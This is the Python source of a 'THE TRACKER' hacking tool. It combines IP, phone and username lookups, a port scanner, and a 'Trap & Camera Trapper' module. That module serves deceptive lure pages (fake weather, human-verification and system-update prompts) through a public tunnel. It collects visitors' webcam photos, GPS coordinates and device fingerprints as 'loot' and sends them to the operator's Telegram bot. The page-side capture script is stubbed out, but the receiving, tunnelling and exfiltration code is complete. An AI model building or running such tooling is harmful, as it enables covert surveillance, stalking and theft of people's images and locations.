#!/usr/bin/env python3
# Tool Name: THE TRACKER
# Version: 2.0.0 Premium Edition

import sys, os, time, subprocess, shutil, socket, json, threading
import http.server, socketserver, urllib.request, urllib.error
import re, base64, random
import importlib.util  # <- এই লাইনটি ঠিক করা হয়েছে
from datetime import datetime, date

class UpdateManager:
    @staticmethod
    def update():
        log_file = "update_log.txt"
        today = str(date.today())
        if os.path.exists(log_file):
            try:
                with open(log_file, "r") as f:
                    if f.read().strip() == today: return
            except Exception: pass
        try:
            subprocess.call(["git","pull"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            with open(log_file, "w") as f: f.write(today)
        except Exception: pass

class InstallManager:
    @staticmethod
    def check():
        required = ['requests','shodan','folium','user_agents','phonenumbers']
        # নিচের লাইনটি ফিক্স করা হয়েছে
        missing = [r for r in required if not importlib.util.find_spec(r)]
        if missing:
            print(f"[*] Installing: {', '.join(missing)}...")
            subprocess.check_call([sys.executable,"-m","pip","install"]+missing)
            print("[+] Restarting..."); os.execv(sys.executable,[sys.executable]+sys.argv)
        try: UpdateManager.update()
        except Exception: pass

InstallManager.check()

try:
    import shodan, folium, user_agents, phonenumbers
    from phonenumbers import geocoder, carrier
    import requests
except Exception: pass

if os.name == 'nt':
    try: os.system('color')
    except Exception: pass

class Colors:
    CYAN='\033[96m'; GREEN='\033[92m'; RED='\033[91m'; YELLOW='\033[93m'
    WHITE='\033[97m'; MAGENTA='\033[95m'; GREY='\033[90m'; BLUE='\033[94m'
    RESET='\033[0m'; BOLD='\033[1m'; DIM='\033[2m'; BLINK='\033[5m'

class Animations:
    @staticmethod
    def typewriter(text, delay=0.008, color=None):
        c = color if color else Colors.CYAN
        for ch in text:
            sys.stdout.write(f"{c}{ch}{Colors.RESET}"); sys.stdout.flush(); time.sleep(delay)
        sys.stdout.write("\n"); sys.stdout.flush()

    @staticmethod
    def spinner(duration=1.5, msg="Loading"):
        frames = ['⠋','⠙','⠹','⠸','⠼','⠴','⠦','⠧','⠇','⠏']
        end = time.time() + duration; i = 0
        while time.time() < end:
            sys.stdout.write(f"\r{Colors.CYAN}{frames[i%len(frames)]} {msg}...{Colors.RESET}")
            sys.stdout.flush(); i += 1; time.sleep(0.07)
        sys.stdout.write(f"\r{Colors.GREEN}✓ {msg} Done!{Colors.RESET}" + " "*10 + "\n")

    @staticmethod
    def progress_bar(duration=1.5, msg="Processing"):
        total = 25
        for i in range(total + 1):
            filled = '█'*i + '░'*(total-i)
            pct = int((i/total)*100)
            sys.stdout.write(f"\r{Colors.CYAN}[{filled}] {Colors.GREEN}{pct:3d}%{Colors.RESET} {msg}")
            sys.stdout.flush(); time.sleep(duration/total)
        print()

    @staticmethod
    def glitch(text, duration=0.6):
        end = time.time() + duration
        chars = "!@#$%^&*()_+-=[]{}|;:,.<>?/~`"
        while time.time() < end:
            line = ''.join(random.choice(chars) if random.random()>0.4 else ch for ch in text)
            sys.stdout.write(f"\r{Colors.RED}{line}{Colors.RESET}"); sys.stdout.flush()
            time.sleep(0.04)
        sys.stdout.write(f"\r{Colors.CYAN}{Colors.BOLD}{text}{Colors.RESET}\n")

    @staticmethod
    def matrix_rain(duration=1.0):
        try: w = shutil.get_terminal_size().columns
        except Exception: w = 60
        chars = "01アイウエオカキクケコサシスセソタチツテト"
        end = time.time() + duration
        while time.time() < end:
            line = ''.join(random.choice(chars) for _ in range(w))
            sys.stdout.write(f"{Colors.GREEN}{Colors.DIM}{line}{Colors.RESET}\n")
            sys.stdout.flush(); time.sleep(0.04)

class Utils:
    _first = True
    @staticmethod
    def clear(): os.system('cls' if os.name=='nt' else 'clear')

    @staticmethod
    def get_free_port():
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.bind(('',0)); return s.getsockname()[1]

    @staticmethod
    def get_script_dir(): return os.path.dirname(os.path.abspath(__file__))

    @staticmethod
    def save_loot(data):
        fp = os.path.join(Utils.get_script_dir(), "loot_log.txt")
        try:
            with open(fp,"a",encoding="utf-8") as f:
                f.write(f"[{datetime.now()}] {data}\n{'-'*50}\n")
            os.chmod(fp, 0o600)
        except Exception: pass

    @staticmethod
    def save_image(b64_data, ip):
        try:
            if "," not in b64_data: return None
            _, encoded = b64_data.split(",", 1)
            data = base64.b64decode(encoded)
            fn = f"cam_{ip.replace(':','_')}_{int(time.time())}.jpg"
            fp = os.path.join(Utils.get_script_dir(), fn)
            with open(fp,"wb") as f: f.write(data)
            try: os.chmod(fp, 0o600)
            except Exception: pass
            return fn
        except Exception: return None

    @staticmethod
    def send_telegram(msg, img_filename=None):
        cfg = ConfigManager.load()
        if "tg_token" in cfg and "tg_id" in cfg:
            try:
                url = f"https://api.telegram.org/bot{cfg['tg_token']}/sendMessage"
                requests.post(url, data={'chat_id':cfg['tg_id'],'text':msg}, timeout=5)
                if img_filename:
                    fp = os.path.join(Utils.get_script_dir(), img_filename)
                    if os.path.exists(fp):
                        with open(fp,'rb') as f:
                            requests.post(f"https://api.telegram.org/bot{cfg['tg_token']}/sendPhoto",
                                          data={'chat_id':cfg['tg_id']}, files={'photo':f}, timeout=10)
            except Exception: pass

    @staticmethod
    def banner():
        Utils.clear()
        if Utils._first:
            Animations.matrix_rain(0.9); Utils.clear(); Utils._first = False
        lines = [
            f"{Colors.CYAN}{Colors.BOLD}  ╔╦╗╦ ╦╔═╗  ╔╦╗╦═╗╔═╗╔═╗╦╔═╔═╗╦═╗{Colors.RESET}",
            f"{Colors.CYAN}{Colors.BOLD}   ║ ╠═╣║╣    ║ ╠╦╝╠═╣║  ╠╩╗║╣ ╠╦╝{Colors.RESET}",
            f"{Colors.CYAN}{Colors.BOLD}   ╩ ╩ ╩╚═╝   ╩ ╩╚═╩ ╩╚═╝╩ ╩╚═╝╩╚═{Colors.RESET}",
        ]
        for ln in lines: print(ln); time.sleep(0.1)
        print(f"{Colors.MAGENTA}{Colors.BOLD} ═══════════════════════════════════════════════════{Colors.RESET}")
        print(f"{Colors.YELLOW}  ⚡ THE TRACKER {Colors.GREY}│{Colors.YELLOW} REDIRECT {Colors.GREY}│{Colors.YELLOW} STEALTH {Colors.GREY}│{Colors.YELLOW} OSINT ⚡{Colors.RESET}")
        print(f"{Colors.MAGENTA}{Colors.BOLD} ═══════════════════════════════════════════════════{Colors.RESET}")
        print(f"{Colors.GREY}                  v2.0.0 Premium Edition{Colors.RESET}\n")

class ConfigManager:
    FILE = "the_tracker_config.json"
    @staticmethod
    def get_config_path(): return os.path.join(Utils.get_script_dir(), ConfigManager.FILE)
    @staticmethod
    def load():
        p = ConfigManager.get_config_path()
        if os.path.exists(p):
            try:
                with open(p,"r",encoding="utf-8") as f: return json.load(f)
            except Exception: return {}
        return {}
    @staticmethod
    def save(key, val):
        d = ConfigManager.load(); d[key] = val
        p = ConfigManager.get_config_path()
        try:
            with open(p,"w",encoding="utf-8") as f: json.dump(d, f)
            os.chmod(p, 0o600)
        except Exception: pass
        print(f"{Colors.GREEN}[+] Config Saved.{Colors.RESET}")

TEMPLATES = {
    '1': ('Weather Check', "# Local Weather Forecast\nAllow location to show your weather.\nShow Weather\n", "https://www.accuweather.com"),
    '2': ('Cloudflare Verify', "# Security Check\nVerify you are human.\nI am Human\n", "https://www.google.com"),
    '3': ('System Update', "# System Update Required\nClick Update to fix vulnerabilities.\nUpdate Now\n", "https://support.microsoft.com/en-us/windows"),
}
BASE_HTML = "{content}"

class ReconModule:
    def get_ip_data(self, t):
        try:
            with urllib.request.urlopen(f"http://ip-api.com/json/{t}?fields=66846719", timeout=5) as u:
                return json.loads(u.read().decode())
        except Exception: return None

    def run_ip(self, target=None):
        t = target if target else input(f"{Colors.YELLOW}┌──(Target IP)\n└─$ {Colors.RESET}").strip()
        if not t: return
        Animations.spinner(1.2, f"Analyzing {t}")
        d = self.get_ip_data(t)
        if d:
            print(f"  {Colors.CYAN}●{Colors.RESET} Geo  : {d.get('city')}, {d.get('country')}")
            print(f"  {Colors.CYAN}●{Colors.RESET} ISP  : {d.get('isp')}")
            if 'lat' in d and 'lon' in d:
                try:
                    m = folium.Map([d['lat'],d['lon']], zoom_start=15)
                    folium.Marker([d['lat'],d['lon']], popup=t).add_to(m)
                    fp = os.path.join(Utils.get_script_dir(), f"map_{t}.html")
                    m.save(fp)
                    print(f"  {Colors.GREEN}●{Colors.RESET} Map  : map_{t}.html")
                except Exception: pass
        cfg = ConfigManager.load()
        if "shodan_api" in cfg:
            try:
                api = shodan.Shodan(cfg["shodan_api"]); h = api.host(t)
                print(f"  {Colors.CYAN}●{Colors.RESET} OS   : {h.get('os')}")
                print(f"  {Colors.CYAN}●{Colors.RESET} Ports: {h.get('ports')}")
            except Exception: pass
        if not target: input(f"\n{Colors.GREY}Enter to return...{Colors.RESET}")

    def run_port(self, target=None):
        t = target if target else input(f"{Colors.YELLOW}┌──(Target IP)\n└─$ {Colors.RESET}").strip()
        if not t: return
        ports = [21,22,80,443,3306,3389,8080]
        Animations.progress_bar(1.5, f"Scanning {len(ports)} ports on {t}")
        for p in ports:
            try:
                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                    s.settimeout(0.5)
                    if s.connect_ex((t,p)) == 0:
                        print(f"  {Colors.GREEN}●{Colors.RESET} Port {p:5} : {Colors.GREEN}OPEN{Colors.RESET}")
            except Exception: pass
        if not target: input(f"\n{Colors.GREY}Enter to return...{Colors.RESET}")

    def run_phone(self):
        p = input(f"{Colors.YELLOW}┌──(Phone +91..)\n└─$ {Colors.RESET}").strip()
        Animations.spinner(0.8, "Validating Phone")
        try:
            parsed = phonenumbers.parse(p)
            if phonenumbers.is_valid_number(parsed):
                print(f"  {Colors.GREEN}●{Colors.RESET} Valid : {Colors.GREEN}YES{Colors.RESET}")
                print(f"  {Colors.CYAN}●{Colors.RESET} Loc   : {geocoder.description_for_number(parsed,'en')}")
                print(f"  {Colors.CYAN}●{Colors.RESET} Net   : {carrier.name_for_number(parsed,'en')}")
            else: print(f"  {Colors.RED}●{Colors.RESET} Invalid Number")
        except Exception: print("  Parse error.")
        input(f"\n{Colors.GREY}Enter to return...{Colors.RESET}")

    def run_domain(self):
        d = input(f"{Colors.YELLOW}┌──(Domain)\n└─$ {Colors.RESET}").strip()
        Animations.spinner(0.8, "Resolving Domain")
        try:
            ip = socket.gethostbyname(d)
            print(f"  {Colors.GREEN}●{Colors.RESET} IP : {Colors.GREEN}{ip}{Colors.RESET}")
        except Exception: print(f"  {Colors.RED}●{Colors.RESET} Not found")
        input(f"\n{Colors.GREY}Enter to return...{Colors.RESET}")

class OSINTModule:
    def run_menu(self):
        while True:
            Utils.banner()
            print(f"{Colors.CYAN}  ┌───── OSINT Tools ─────┐{Colors.RESET}")
            print(f"{Colors.CYAN}  │{Colors.RESET} {Colors.GREEN}[1]{Colors.RESET} Email Breach Check {Colors.CYAN}│{Colors.RESET}")
            print(f"{Colors.CYAN}  │{Colors.RESET} {Colors.GREEN}[2]{Colors.RESET} Username Scanner   {Colors.CYAN}│{Colors.RESET}")
            print(f"{Colors.CYAN}  │{Colors.RESET} {Colors.RED}[0]{Colors.RESET} Back to Main       {Colors.CYAN}│{Colors.RESET}")
            print(f"{Colors.CYAN}  └───────────────────────┘{Colors.RESET}")
            c = input(f"\n{Colors.GREEN}┌──(osint)\n└─$ {Colors.RESET}").strip()
            if c == '1': self.run_email()
            elif c == '2': self.run_username()
            elif c == '0': break

    def run_email(self):
        email = input(f"{Colors.YELLOW}┌──(Email)\n└─$ {Colors.RESET}").strip()
        if not email: return
        cfg = ConfigManager.load()
        api_key = cfg.get("hibp_api")
        if not api_key:
            print(f"{Colors.RED}[!] HIBP API Key missing. Add in Settings [6].{Colors.RESET}")
            input(f"\n{Colors.GREY}Enter...{Colors.RESET}"); return
        Animations.spinner(1.2, f"Checking breaches for {email}")
        try:
            url = f"https://haveibeenpwned.com/api/v3/breachedaccount/{email}?truncateResponse=false"
            req = urllib.request.Request(url, headers={'User-Agent':'The-Tracker-Tool','hibp-api-key':api_key})
            with urllib.request.urlopen(req, timeout=10) as resp:
                data = json.loads(resp.read().decode())
                if data:
                    print(f"{Colors.RED}[+] {len(data)} breach(es) found!{Colors.RESET}")
                    for b in data:
                        print(f"  ● {b.get('Name')} ({b.get('BreachDate')}) : {b.get('Domain')}")
                        Utils.save_loot(f"BREACH: {email} | {b.get('Name')}")
        except urllib.error.HTTPError as e:
            if e.code == 404: print(f"{Colors.GREEN}[+] Clean - No breaches!{Colors.RESET}")
            else: print(f"{Colors.RED}[!] HTTP {e.code}{Colors.RESET}")
        except Exception as e: print(f"{Colors.RED}[!] {e}{Colors.RESET}")
        input(f"\n{Colors.GREY}Enter...{Colors.RESET}")

    def run_username(self):
        u = input(f"{Colors.YELLOW}┌──(Username)\n└─$ {Colors.RESET}").strip()
        if not u: return
        Animations.progress_bar(1.5, f"Scanning platforms for '{u}'")
        platforms = {
            "GitHub":f"https://github.com/{u}","Instagram":f"https://www.instagram.com/{u}/",
            "Twitter/X":f"https://twitter.com/{u}","Reddit":f"https://www.reddit.com/user/{u}",
            "Pinterest":f"https://pinterest.com/{u}","TikTok":f"https://www.tiktok.com/@{u}",
            "Telegram":f"https://t.me/{u}"
        }
        headers = {'User-Agent':'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'}
        for name, url in platforms.items():
            try:
                req = urllib.request.Request(url, headers=headers)
                with urllib.request.urlopen(req, timeout=5) as r:
                    if r.status == 200:
                        print(f"  {Colors.GREEN}● {name:10} FOUND{Colors.RESET} → {url}")
                        Utils.save_loot(f"SOCIAL: {u} on {name}")
            except urllib.error.HTTPError as e:
                if e.code == 404: print(f"  {Colors.RED}● {name:10} NOT FOUND{Colors.RESET}")
                else: print(f"  {Colors.YELLOW}● {name:10} HTTP {e.code}{Colors.RESET}")
            except Exception: print(f"  {Colors.GREY}● {name:10} TIMEOUT{Colors.RESET}")
        input(f"\n{Colors.GREY}Enter...{Colors.RESET}")

class WorkflowEngine:
    def run_full_scan(self):
        t = input(f"{Colors.YELLOW}┌──(Target IP)\n└─$ {Colors.RESET}").strip()
        if not t: return
        print(f"\n{Colors.MAGENTA}═══ AUTOMATED WORKFLOW ═══{Colors.RESET}")
        ReconModule().run_ip(t); ReconModule().run_port(t)
        print(f"\n{Colors.GREEN}[✓] Workflow Complete!{Colors.RESET}")
        input(f"{Colors.GREY}Enter...{Colors.RESET}")

class TrapServer(http.server.SimpleHTTPRequestHandler):
    redirect_url = "https://google.com"
    template_code = TEMPLATES['1'][1]
    def log_message(self, format, *args): return
    def do_GET(self):
        try:
            self.send_response(200); self.send_header("Content-type","text/html"); self.end_headers()
            html = BASE_HTML.format(content=TrapServer.template_code, redirect_url=TrapServer.redirect_url)
            self.wfile.write(html.encode('utf-8'))
        except Exception: pass
    def do_POST(self):
        try:
            client_ip = self.client_address[0]
            cf = self.headers.get('CF-Connecting-IP'); fw = self.headers.get('X-Forwarded-For')
            if cf and '.' in cf: client_ip = cf
            elif fw:
                for ip in [x.strip() for x in fw.split(',')]:
                    if '.' in ip and ':' not in ip: client_ip = ip; break
            cl = self.headers.get('Content-Length')
            if not cl: self.send_response(400); self.end_headers(); return
            d = json.loads(self.rfile.read(int(cl)).decode('utf-8'))
            if d.get('type') == 'cam':
                fname = Utils.save_image(d.get('img'), client_ip)
                if fname:
                    print(f"\n{Colors.RED}{Colors.BOLD}📷 [CAM CAPTURED] {fname}{Colors.RESET}")
                    Utils.send_telegram(f"📷 Cam | IP: {client_ip}", fname)
            elif d.get('type') == 'geo':
                lat, lon = d.get('lat'), d.get('lon')
                link = f"https://www.google.com/maps?q={lat},{lon}"
                print(f"\n{Colors.RED}{Colors.BOLD}📍 [LOCATION] {lat}, {lon}{Colors.RESET}")
                print(f"{Colors.YELLOW}>>> {link} <<<{Colors.RESET}")
                Utils.save_loot(f"GEO: {lat},{lon} | IP: {client_ip}")
                Utils.send_telegram(f"📍 Location | {client_ip}\n{link}")
            elif d.get('type') == 'passive':
                gpu = d.get('g','').lower(); pred = "Unknown"
                if "mali" in gpu: pred = "Android (Mali)"
                elif "adreno" in gpu: pred = "Android (Adreno)"
                elif "apple" in gpu or "iphone" in d.get('ua','').lower(): pred = "iOS"
                elif any(x in gpu for x in ("nvidia","intel","amd")): pred = "Desktop/PC"
                report = (f"[+] FINGERPRINT | {client_ip} | {datetime.now().strftime('%H:%M:%S')}\n"
                          f"Device: {pred} | {d.get('plat')} | TZ: {d.get('tz')}\n"
                          f"Screen: {d.get('w')}x{d.get('h')} | Cores: {d.get('c')} | RAM: {d.get('m')}GB\n"
                          f"Battery: {d.get('b')} | GPU: {d.get('g')}")
                print(f"\n{Colors.CYAN}{report}{Colors.RESET}")
                Utils.save_loot(report); Utils.send_telegram(report)
            self.send_response(200); self.end_headers()
        except Exception:
            try: self.send_response(400); self.end_headers()
            except Exception: pass

class TrapManager:
    def run(self):
        print(f"\n{Colors.CYAN}[?] Select Trap Template:{Colors.RESET}")
        for k,v in TEMPLATES.items(): print(f"  {Colors.GREEN}[{k}]{Colors.RESET} {v[0]}")
        ch = input(f"{Colors.YELLOW} > {Colors.RESET}").strip()
        if ch in TEMPLATES:
            TrapServer.template_code = TEMPLATES[ch][1]
            TrapServer.redirect_url = TEMPLATES[ch][2]
        port = Utils.get_free_port()
        httpd = None
        try:
            httpd = socketserver.ThreadingTCPServer(("",port), TrapServer)
            threading.Thread(target=httpd.serve_forever, daemon=True).start()
        except Exception as e:
            print(f"{Colors.RED}[!] Server error: {e}{Colors.RESET}"); return
        print(f"{Colors.GREEN}[+] Local: http://localhost:{port}{Colors.RESET}")
        Animations.spinner(1.5, "Starting Tunnel")
        proc = None
        try:
            if shutil.which("cloudflared"):
                proc = subprocess.Popen(["cloudflared","tunnel","--url",f"http://localhost:{port}"],
                                        stdout=subprocess.PIPE, stderr=subprocess.PIPE)
                while True:
                    line = proc.stderr.readline().decode('utf-8', errors='ignore')
                    if not line and proc.poll() is not None: break
                    if "trycloudflare.com" in line:
                        m = re.search(r"(?P<url>https?://[^\s]+trycloudflare\.com)", line)
                        if m:
                            print(f"\n{Colors.GREEN}{Colors.BOLD}>>> LINK: {m.group('url')} <<<{Colors.RESET}\n")
                            break
            else:
                proc = subprocess.Popen(["ssh","-o","StrictHostKeyChecking=no","-R",f"80:localhost:{port}","serveo.net"],
                                        stdout=subprocess.PIPE, stderr=subprocess.PIPE)
                print(f"{Colors.GREY}(Serveo started){Colors.RESET}")
            print(f"{Colors.GREEN}[+] Listening for victims... (Ctrl+C to stop){Colors.RESET}")
            while True: time.sleep(1)
        except KeyboardInterrupt:
            print(f"\n{Colors.YELLOW}[*] Stopping...{Colors.RESET}")
        finally:
            if proc:
                try: proc.terminate(); proc.wait(timeout=2)
                except Exception:
                    try: proc.kill()
                    except Exception: pass
            if httpd:
                try: httpd.shutdown(); httpd.server_close()
                except Exception: pass

def main():
    while True:
        Utils.banner()
        print(f"{Colors.CYAN}  ┌─────────── MAIN MENU ───────────┐{Colors.RESET}")
        print(f"{Colors.CYAN}  │{Colors.RESET} {Colors.GREEN}[01]{Colors.RESET} IP Tracker                {Colors.CYAN}│{Colors.RESET}")
        print(f"{Colors.CYAN}  │{Colors.RESET} {Colors.GREEN}[02]{Colors.RESET} Port Scanner              {Colors.CYAN}│{Colors.RESET}")
        print(f"{Colors.CYAN}  │{Colors.RESET} {Colors.GREEN}[03]{Colors.RESET} Phone Tracker             {Colors.CYAN}│{Colors.RESET}")
        print(f"{Colors.CYAN}  │{Colors.RESET} {Colors.GREEN}[04]{Colors.RESET} Domain Intel              {Colors.CYAN}│{Colors.RESET}")
        print(f"{Colors.CYAN}  │{Colors.RESET} {Colors.GREEN}[05]{Colors.RESET} Trap & Camera Trapper     {Colors.CYAN}│{Colors.RESET}")
        print(f"{Colors.CYAN}  │{Colors.RESET} {Colors.GREEN}[06]{Colors.RESET} Settings                  {Colors.CYAN}│{Colors.RESET}")
        print(f"{Colors.CYAN}  │{Colors.RESET} {Colors.GREEN}[07]{Colors.RESET} Email & Social OSINT      {Colors.CYAN}│{Colors.RESET}")
        print(f"{Colors.CYAN}  │{Colors.RESET} {Colors.GREEN}[08]{Colors.RESET} Automate All              {Colors.CYAN}│{Colors.RESET}")
        print(f"{Colors.CYAN}  │{Colors.RESET} {Colors.RED}[00]{Colors.RESET} Exit                      {Colors.CYAN}│{Colors.RESET}")
        print(f"{Colors.CYAN}  └─────────────────────────────────┘{Colors.RESET}")
        c = input(f"\n{Colors.GREEN}┌──({Colors.RED}the-tracker㉿kali{Colors.GREEN})─[{Colors.CYAN}~{Colors.GREEN}]\n└─$ {Colors.RESET}").strip()
        if c in ('1','01'): ReconModule().run_ip()
        elif c in ('2','02'): ReconModule().run_port()
        elif c in ('3','03'): ReconModule().run_phone()
        elif c in ('4','04'): ReconModule().run_domain()
        elif c in ('5','05'): TrapManager().run()
        elif c in ('6','06'):
            ConfigManager.save("shodan_api", input("Shodan API: ").strip())
            ConfigManager.save("tg_token", input("TG Token: ").strip())
            ConfigManager.save("tg_id", input("TG Chat ID: ").strip())
            ConfigManager.save("hibp_api", input("HIBP API Key: ").strip())
        elif c in ('7','07'): OSINTModule().run_menu()
        elif c in ('8','08'): WorkflowEngine().run_full_scan()
        elif c in ('0','00'): 
            Animations.glitch("GOODBYE", 0.5); break

if __name__ == "__main__":
    main()
